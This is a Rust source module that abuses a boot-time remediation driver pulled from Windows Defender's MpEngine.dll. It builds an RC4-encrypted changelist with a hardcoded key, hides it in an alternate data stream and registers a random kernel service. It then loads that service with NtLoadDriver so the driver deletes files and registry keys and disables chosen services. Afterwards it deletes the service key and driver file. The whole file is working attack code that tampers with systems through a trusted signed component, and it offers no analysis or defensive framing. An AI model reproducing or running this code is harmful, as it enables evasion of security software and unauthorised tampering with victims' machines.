use std::path::{Path, PathBuf};
use std::time::{SystemTime, UNIX_EPOCH};

use windows_sys::Win32::Foundation::{FreeLibrary, GetLastError, HMODULE, HRSRC};
use windows_sys::Win32::System::LibraryLoader::{
    FindResourceW, LoadLibraryExW, LoadResource, LockResource, SizeofResource,
    LOAD_LIBRARY_AS_DATAFILE,
};
use windows_sys::Win32::System::Registry::{RegDeleteTreeW, HKEY_LOCAL_MACHINE};

use crate::sys::{wide, wide_path};

const BTR_KEY: [u8; 256] = [
    0x1e, 0x87, 0x78, 0x1b, 0x8d, 0xbb, 0xa8, 0x44, 0xce, 0x69, 0x70, 0x2c, 0x0c, 0x78, 0xb7, 0x86,
    0xa3, 0xf6, 0x23, 0xb7, 0x38, 0xf4, 0xed, 0xf9, 0xaf, 0x83, 0x53, 0x0f, 0xb3, 0xfc, 0x54, 0xfa,
    0xa2, 0x1e, 0xb9, 0xcf, 0x13, 0x32, 0xfd, 0x0f, 0x0d, 0xa9, 0x54, 0xf6, 0x87, 0xcb, 0x9e, 0x18,
    0x27, 0x96, 0x97, 0x90, 0x0e, 0x54, 0xfb, 0x31, 0x7c, 0x9c, 0xbc, 0xe4, 0x8e, 0x23, 0xd0, 0x53,
    0x71, 0xec, 0xc1, 0x59, 0x51, 0xb7, 0xf3, 0x64, 0x9d, 0x7c, 0xa3, 0x3e, 0xd6, 0x8d, 0xc9, 0x04,
    0x7e, 0x82, 0xc9, 0xba, 0xad, 0x96, 0x99, 0xd0, 0xd4, 0x58, 0xcb, 0x84, 0x7c, 0xa9, 0xff, 0xbe,
    0x3c, 0x8a, 0x77, 0x52, 0x33, 0x55, 0x7d, 0xde, 0x13, 0xa8, 0xb1, 0x40, 0x87, 0xcc, 0x1b, 0xc8,
    0xf1, 0x0f, 0x6e, 0xcd, 0xd0, 0x83, 0xa9, 0x59, 0xcf, 0xf8, 0x4a, 0x9d, 0x1d, 0x50, 0x75, 0x5e,
    0x3e, 0x19, 0x18, 0x18, 0xaf, 0x23, 0xe2, 0x29, 0x35, 0x58, 0x76, 0x6d, 0x2c, 0x07, 0xe2, 0x57,
    0x12, 0xb2, 0xca, 0x0b, 0x53, 0x5e, 0xd8, 0xf6, 0xc5, 0x6c, 0xe7, 0x3d, 0x24, 0xbd, 0xd0, 0x29,
    0x17, 0x71, 0x86, 0x1a, 0x54, 0xb4, 0xc2, 0x85, 0xa9, 0xa3, 0xdb, 0x7a, 0xca, 0x6d, 0x22, 0x4a,
    0xea, 0xcd, 0x62, 0x1d, 0xb9, 0xfb, 0xa2, 0x2e, 0xd1, 0xe9, 0xe1, 0x1d, 0x75, 0xbe, 0xd7, 0xdc,
    0x0e, 0xcb, 0x0a, 0x8e, 0x68, 0xc2, 0xff, 0x12, 0x63, 0x40, 0x8d, 0xc8, 0x08, 0xdf, 0xfd, 0x16,
    0x4b, 0x11, 0x67, 0x74, 0xcd, 0x6b, 0x9b, 0x8d, 0x05, 0x41, 0x1e, 0xd6, 0x26, 0x2e, 0x42, 0x9b,
    0xa4, 0x95, 0x67, 0x6b, 0x83, 0x98, 0xdb, 0x2f, 0x35, 0xd3, 0xc1, 0xb9, 0xce, 0xd5, 0x26, 0x36,
    0xf2, 0x76, 0x5e, 0x1a, 0x95, 0xcb, 0x7c, 0xa4, 0xc3, 0xdd, 0xab, 0xdd, 0xbf, 0xf3, 0x82, 0x53,
];

#[repr(C)]
struct UnicodeString {
    length: u16,
    maximum_length: u16,
    buffer: *mut u16,
}

#[link(name = "ntdll")]
unsafe extern "system" {
    fn NtLoadDriver(driver_service_name: *const UnicodeString) -> i32;
    fn NtUnloadDriver(driver_service_name: *const UnicodeString) -> i32;
}

#[repr(C)]
struct BtrGlobalHeader {
    magic: u32,
    version: u32,
    payload_offset: u32,
    global_crc: u32,
    trans_id_low: u32,
    trans_id_high: u32,
}

#[repr(C)]
struct BtrItemHeader {
    data_size: u32,
    action: u32,
    header_crc: u32,
    data_crc: u32,
}

#[derive(Debug, Clone)]
pub enum BtrAction<'a> {
    DeleteFile(&'a str),
    DeleteDir(&'a str),
    DeleteKey(&'a str),
    DeleteValue(&'a str, &'a str),
    SetDword(&'a str, &'a str, u32),
}

#[derive(Debug, Clone)]
pub struct StagedTransaction {
    pub service_name: String,
    pub driver_path: PathBuf,
}

fn crc32(data: &[u8]) -> u32 {
    let mut crc: u32 = 0xFFFF_FFFF;
    for byte in data {
        crc ^= *byte as u32;
        for _ in 0..8 {
            if (crc & 1) != 0 {
                crc = (crc >> 1) ^ 0xEDB8_8320;
            } else {
                crc >>= 1;
            }
        }
    }
    return crc;
}

fn rc4(data: &mut [u8], key: &[u8]) {
    let mut state = [0u8; 256];
    for (index, slot) in state.iter_mut().enumerate() {
        *slot = index as u8;
    }
    let mut j: usize = 0;
    for i in 0..256 {
        j = (j + state[i] as usize + key[i % key.len()] as usize) % 256;
        state.swap(i, j);
    }
    let mut i: usize = 0;
    let mut j: usize = 0;
    for byte in data.iter_mut() {
        i = (i + 1) % 256;
        j = (j + state[i] as usize) % 256;
        state.swap(i, j);
        let k = state[(state[i] as usize + state[j] as usize) % 256];
        *byte ^= k;
    }
    return;
}

fn append_u32(buffer: &mut Vec<u8>, value: u32) {
    buffer.extend_from_slice(&value.to_le_bytes());
    return;
}

fn append_wstring(buffer: &mut Vec<u8>, text: &str) {
    for unit in text.encode_utf16() {
        buffer.extend_from_slice(&unit.to_le_bytes());
    }
    buffer.extend_from_slice(&[0u8, 0u8]);
    return;
}

fn with_padding(mut data: Vec<u8>) -> Vec<u8> {
    data.extend_from_slice(&[0u8, 0u8, 0u8, 0u8]);
    return data;
}

fn build_item(action: u32, mut item_data: Vec<u8>) -> Vec<u8> {
    let data_crc = crc32(&item_data);
    let mut header = BtrItemHeader {
        data_size: item_data.len() as u32,
        action,
        header_crc: 0,
        data_crc,
    };
    let header_bytes =
        unsafe { std::slice::from_raw_parts(&header as *const BtrItemHeader as *const u8, std::mem::size_of::<BtrItemHeader>()) };
    header.header_crc = crc32(header_bytes);
    let mut result = Vec::new();
    let final_header_bytes = unsafe {
        std::slice::from_raw_parts(&header as *const BtrItemHeader as *const u8, std::mem::size_of::<BtrItemHeader>())
    };
    result.extend_from_slice(final_header_bytes);
    result.append(&mut item_data);
    return result;
}

fn nt_path(path: &str) -> String {
    if path.starts_with(r"\??\") || path.starts_with(r"\SystemRoot") || path.starts_with(r"\Registry\") {
        return path.to_owned();
    }
    return format!(r"\??\{path}");
}

fn delete_path_item(action: u32, path: &str) -> Vec<u8> {
    let mut data = Vec::new();
    append_wstring(&mut data, &nt_path(path));
    return build_item(action, with_padding(data));
}

fn delete_file_item(path: &str) -> Vec<u8> {
    return delete_path_item(1, path);
}

fn delete_key_item(key_nt: &str) -> Vec<u8> {
    let mut data = Vec::new();
    append_u32(&mut data, 0);
    append_wstring(&mut data, key_nt);
    return build_item(4, with_padding(data));
}

fn delete_value_item(key_nt: &str, value_name: &str) -> Vec<u8> {
    let full_path = format!("{key_nt}\\\\{value_name}");
    let mut data = Vec::new();
    append_u32(&mut data, 0);
    append_wstring(&mut data, &full_path);
    return build_item(5, with_padding(data));
}

fn set_dword_item(key_nt: &str, value_name: &str, value: u32) -> Vec<u8> {
    let full_path = format!("{key_nt}\\\\{value_name}");
    let mut data = Vec::new();
    append_u32(&mut data, 0);
    append_u32(&mut data, 4);
    append_u32(&mut data, 4);
    append_wstring(&mut data, &full_path);
    append_u32(&mut data, value);
    return build_item(6, with_padding(data));
}

fn action_item(action: &BtrAction<'_>) -> Vec<u8> {
    return match action {
        BtrAction::DeleteFile(path) => delete_path_item(1, path),
        BtrAction::DeleteDir(path) => delete_path_item(2, path),
        BtrAction::DeleteKey(key_nt) => delete_key_item(key_nt),
        BtrAction::DeleteValue(key_nt, name) => delete_value_item(key_nt, name),
        BtrAction::SetDword(key_nt, name, value) => set_dword_item(key_nt, name, *value),
    };
}

fn random_service_name() -> String {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(0);
    let mixed = nanos ^ ((std::process::id() as u64) << 17);
    let mut name = String::from("wf");
    let mut value = mixed;
    for _ in 0..8 {
        let letter = (value % 26) as u8 + b'a';
        name.push(letter as char);
        value = value / 26 + 7;
    }
    return name;
}

fn find_mpengine_recursive(dir: &Path, depth: u32, best: &mut Option<(PathBuf, SystemTime)>) {
    if depth > 6 {
        return;
    }
    let entries = match std::fs::read_dir(dir) {
        Ok(entries) => entries,
        Err(_) => return,
    };
    for entry in entries.flatten() {
        let path = entry.path();
        let metadata = match entry.metadata() {
            Ok(metadata) => metadata,
            Err(_) => continue,
        };
        if metadata.is_dir() {
            find_mpengine_recursive(&path, depth + 1, best);
        } else if metadata.is_file() {
            let name = entry.file_name();
            if name.to_string_lossy().eq_ignore_ascii_case("MpEngine.dll") {
                let modified = metadata.modified().unwrap_or(UNIX_EPOCH);
                let replace = match best {
                    Some((_, current)) if *current >= modified => false,
                    _ => true,
                };
                if replace {
                    *best = Some((path, modified));
                }
            }
        }
    }
    return;
}

pub fn find_mpengine() -> Option<PathBuf> {
    let roots = [
        PathBuf::from(r"C:\ProgramData\Microsoft\Windows Defender\Definition Updates"),
        PathBuf::from(r"C:\ProgramData\Microsoft\Windows Defender\Platform"),
        PathBuf::from(r"C:\Program Files\Windows Defender"),
    ];
    let mut best: Option<(PathBuf, SystemTime)> = None;
    for root in roots {
        if root.exists() {
            find_mpengine_recursive(&root, 0, &mut best);
        }
    }
    return best.map(|(path, _)| path);
}

fn extract_btr_driver(mpengine: &Path) -> Result<Vec<u8>, String> {
    unsafe {
        let path_w = wide_path(mpengine);
        let module: HMODULE = LoadLibraryExW(path_w.as_ptr(), std::ptr::null_mut(), LOAD_LIBRARY_AS_DATAFILE);
        if module.is_null() {
            return Err(format!(
                "LoadLibraryExW({}) failed (error {})",
                mpengine.display(),
                GetLastError()
            ));
        }
        let res_name = wide("BOOTTIMETOOL");
        let res_type = wide("PACKEDBINARY");
        let resource: HRSRC = FindResourceW(module, res_name.as_ptr(), res_type.as_ptr());
        if resource.is_null() {
            FreeLibrary(module);
            return Err(String::from("BOOTTIMETOOL/PACKEDBINARY resource not found in MpEngine.dll"));
        }
        let handle = LoadResource(module, resource);
        if handle.is_null() {
            FreeLibrary(module);
            return Err(String::from("LoadResource failed"));
        }
        let size = SizeofResource(module, resource);
        let pointer = LockResource(handle);
        if pointer.is_null() || size == 0 {
            FreeLibrary(module);
            return Err(String::from("LockResource returned no data"));
        }
        let bytes = std::slice::from_raw_parts(pointer as *const u8, size as usize).to_vec();
        FreeLibrary(module);
        let key_present = bytes.windows(BTR_KEY.len()).any(|window| window == BTR_KEY);
        if !key_present {
            return Err(String::from("extracted BTR driver does not contain the expected RC4 key"));
        }
        return Ok(bytes);
    }
}

fn create_service(driver_path: &Path, service_name: &str, config_path: &str, driver_string: &str) -> Result<(), String> {
    let service_key_path = format!(r"SYSTEM\CurrentControlSet\Services\{service_name}");
    let hklm = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE);
    let (key, _) = hklm
        .create_subkey(&service_key_path)
        .map_err(|err| format!("create BTR service key failed: {err}"))?;
    key.set_value("Type", &1u32)
        .map_err(|err| format!("set BTR Type failed: {err}"))?;
    key.set_value("Start", &1u32)
        .map_err(|err| format!("set BTR Start failed: {err}"))?;
    key.set_value("ErrorControl", &0u32)
        .map_err(|err| format!("set BTR ErrorControl failed: {err}"))?;
    key.set_value("Group", &"Boot Bus Extender")
        .map_err(|err| format!("set BTR Group failed: {err}"))?;
    key.set_value("ImagePath", &format!(r"\??\{}", driver_path.display()))
        .map_err(|err| format!("set BTR ImagePath failed: {err}"))?;
    key.set_value("Args", &config_path)
        .map_err(|err| format!("set BTR Args failed: {err}"))?;
    let _ = driver_string;
    return Ok(());
}

fn build_blob(actions: &[BtrAction<'_>], feedback_nt: &str) -> Vec<u8> {
    let mut global_payload = Vec::new();
    append_wstring(&mut global_payload, feedback_nt);
    let trans_id_low = crc32(&global_payload);
    let trans_id_high = global_payload.len() as u32;
    let mut header = BtrGlobalHeader {
        magic: 0xFEE1_DEAD,
        version: 2,
        payload_offset: 0x10,
        global_crc: 0,
        trans_id_low,
        trans_id_high,
    };
    let header_bytes = unsafe {
        std::slice::from_raw_parts(&header as *const BtrGlobalHeader as *const u8, std::mem::size_of::<BtrGlobalHeader>())
    };
    header.global_crc = crc32(header_bytes);
    let final_header_bytes = unsafe {
        std::slice::from_raw_parts(&header as *const BtrGlobalHeader as *const u8, std::mem::size_of::<BtrGlobalHeader>())
    };
    let mut blob = Vec::new();
    blob.extend_from_slice(final_header_bytes);
    blob.extend_from_slice(&global_payload);
    blob.extend_from_slice(&delete_file_item(r"\SystemRoot\Temp\BootClean.log"));
    for action in actions {
        blob.extend_from_slice(&action_item(action));
    }
    rc4(&mut blob, &BTR_KEY);
    return blob;
}

fn stage_transaction(work_dir: &Path, actions: &[BtrAction<'_>]) -> Result<StagedTransaction, String> {
    if actions.is_empty() {
        return Err(String::from("no BTR actions"));
    }
    let mpengine = find_mpengine().ok_or_else(|| String::from("MpEngine.dll not found"))?;
    let driver_bytes = extract_btr_driver(&mpengine)?;
    let service_name = random_service_name();
    let driver_path = work_dir.join(format!("{service_name}.sys"));
    let driver_string = driver_path.to_string_lossy().to_string();
    let config_path = format!("{driver_string}:changelist");
    let feedback_path = format!("{driver_string}:{service_name}.dat");
    let feedback_nt = format!(r"\??\{feedback_path}");
    std::fs::write(&driver_path, &driver_bytes)
        .map_err(|err| format!("write BTR driver failed: {err}"))?;
    let blob = build_blob(actions, &feedback_nt);
    std::fs::write(&config_path, &blob)
        .map_err(|err| format!("write BTR changelist ADS failed: {err}"))?;
    create_service(&driver_path, &service_name, &config_path, &driver_string)?;
    return Ok(StagedTransaction {
        service_name,
        driver_path,
    });
}

fn nt_service_path(service_name: &str) -> Vec<u16> {
    let nt_path = format!(r"\Registry\Machine\System\CurrentControlSet\Services\{service_name}");
    let mut wide: Vec<u16> = nt_path.encode_utf16().collect();
    wide.push(0);
    return wide;
}

fn load_service(service_name: &str) -> i32 {
    let mut path = nt_service_path(service_name);
    let path_len = path.len() - 1;
    let unicode = UnicodeString {
        length: (path_len * 2) as u16,
        maximum_length: (path.len() * 2) as u16,
        buffer: path.as_mut_ptr(),
    };
    return unsafe { NtLoadDriver(&unicode) };
}

fn unload_service(service_name: &str) -> i32 {
    let mut path = nt_service_path(service_name);
    let path_len = path.len() - 1;
    let unicode = UnicodeString {
        length: (path_len * 2) as u16,
        maximum_length: (path.len() * 2) as u16,
        buffer: path.as_mut_ptr(),
    };
    return unsafe { NtUnloadDriver(&unicode) };
}

fn cleanup_service(staged: &StagedTransaction) {
    let service_key_path = format!(r"SYSTEM\CurrentControlSet\Services\{}", staged.service_name);
    let key_w = wide(&service_key_path);
    unsafe {
        RegDeleteTreeW(HKEY_LOCAL_MACHINE, key_w.as_ptr());
    }
    crate::sys::delete_file_retry(&staged.driver_path);
    return;
}

pub fn execute_live(work_dir: &Path, actions: &[BtrAction<'_>]) -> Result<(), String> {
    let staged = stage_transaction(work_dir, actions)?;
    let load_status = load_service(&staged.service_name);
    std::thread::sleep(std::time::Duration::from_millis(1000));
    let _ = unload_service(&staged.service_name);
    cleanup_service(&staged);
    let accepted = load_status == 0 || load_status == 0xC000_0056u32 as i32;
    if !accepted {
        return Err(format!(
            "NtLoadDriver(BTR) failed with status 0x{:08x}",
            load_status as u32
        ));
    }
    return Ok(());
}

pub fn disable_services(work_dir: &Path, services: &[&str]) -> Result<Vec<String>, String> {
    if services.is_empty() {
        return Ok(Vec::new());
    }
    let changes: Vec<(&str, u32)> = services.iter().map(|service| (*service, 4)).collect();
    set_service_starts(work_dir, &changes)?;
    return Ok(services.iter().map(|service| String::from(*service)).collect());
}

pub fn set_service_starts(work_dir: &Path, changes: &[(&str, u32)]) -> Result<(), String> {
    if changes.is_empty() {
        return Ok(());
    }
    let mut actions: Vec<BtrAction<'_>> = Vec::new();
    let keys: Vec<String> = changes
        .iter()
        .map(|(service, _)| format!(r"\Registry\Machine\SYSTEM\CurrentControlSet\Services\{service}"))
        .collect();
    for (index, (_, start)) in changes.iter().enumerate() {
        actions.push(BtrAction::SetDword(&keys[index], "Start", *start));
    }
    execute_live(work_dir, &actions)?;
    let mut failed: Vec<String> = Vec::new();
    for (service, expected) in changes {
        let key_path = format!(r"SYSTEM\CurrentControlSet\Services\{service}");
        let value = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE)
            .open_subkey(&key_path)
            .ok()
            .and_then(|key| key.get_value::<u32, _>("Start").ok());
        if value != Some(*expected) {
            failed.push(format!("{service}={value:?} (wanted {expected})"));
        }
    }
    if !failed.is_empty() {
        return Err(format!("service Start not updated: {}", failed.join(", ")));
    }
    return Ok(());
}
